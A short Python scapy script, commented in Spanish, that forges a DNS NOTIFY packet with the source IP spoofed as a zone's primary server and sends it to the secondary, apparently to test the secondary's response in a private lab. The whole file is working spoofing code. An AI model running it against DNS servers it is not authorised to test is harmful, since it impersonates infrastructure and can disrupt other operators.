from scapy.all import *

# Antes de ejecutar este script se debe:
#
# 1. Identificar los servidores DNS del dominio: 
# dig +short NS tu-dominio-de-prueba.com
#
# 2. Identificar al Primario (Maestro) y Secundario (Esclavo):
# dig +short SOA tu-dominio-de-prueba.com
#
# 3.Preparar la Monitorización (El "Listener"):
# sudo tcpdump -i eth0 host 192.168.1.20 and port 53 -n

# Variables del entorno de prueba
IP_MAESTRO = "192.168.1.10"     # La IP que vamos a falsificar (Spoofing)
IP_ESCLAVO = "192.168.1.20"     # El servidor secundario que estamos evaluando
DOMINIO = "ejemplo.local"       # El dominio de la zona

print(f"[*] Enviando paquete NOTIFY falsificado a {IP_ESCLAVO} haciéndonos pasar por {IP_MAESTRO}")

# Construcción del paquete a nivel de Red (IP) y Transporte (UDP)
capa_ip = IP(src=IP_MAESTRO, dst=IP_ESCLAVO)
capa_udp = UDP(sport=RandShort(), dport=53)

# Construcción del paquete a nivel de Aplicación (DNS)
# opcode=4 significa "NOTIFY"
# aa=1 significa "Authoritative Answer" (requerido por el estándar)
capa_dns = DNS(opcode=4, 
               aa=1, 
               rd=0, 
               qd=DNSQR(qname=DOMINIO, qtype="SOA"))

# Ensamblar y enviar el paquete
paquete_completo = capa_ip / capa_udp / capa_dns
send(paquete_completo, verbose=False)

print("[+] Paquete enviado. Revisa tcpdump/Wireshark para ver la reacción.")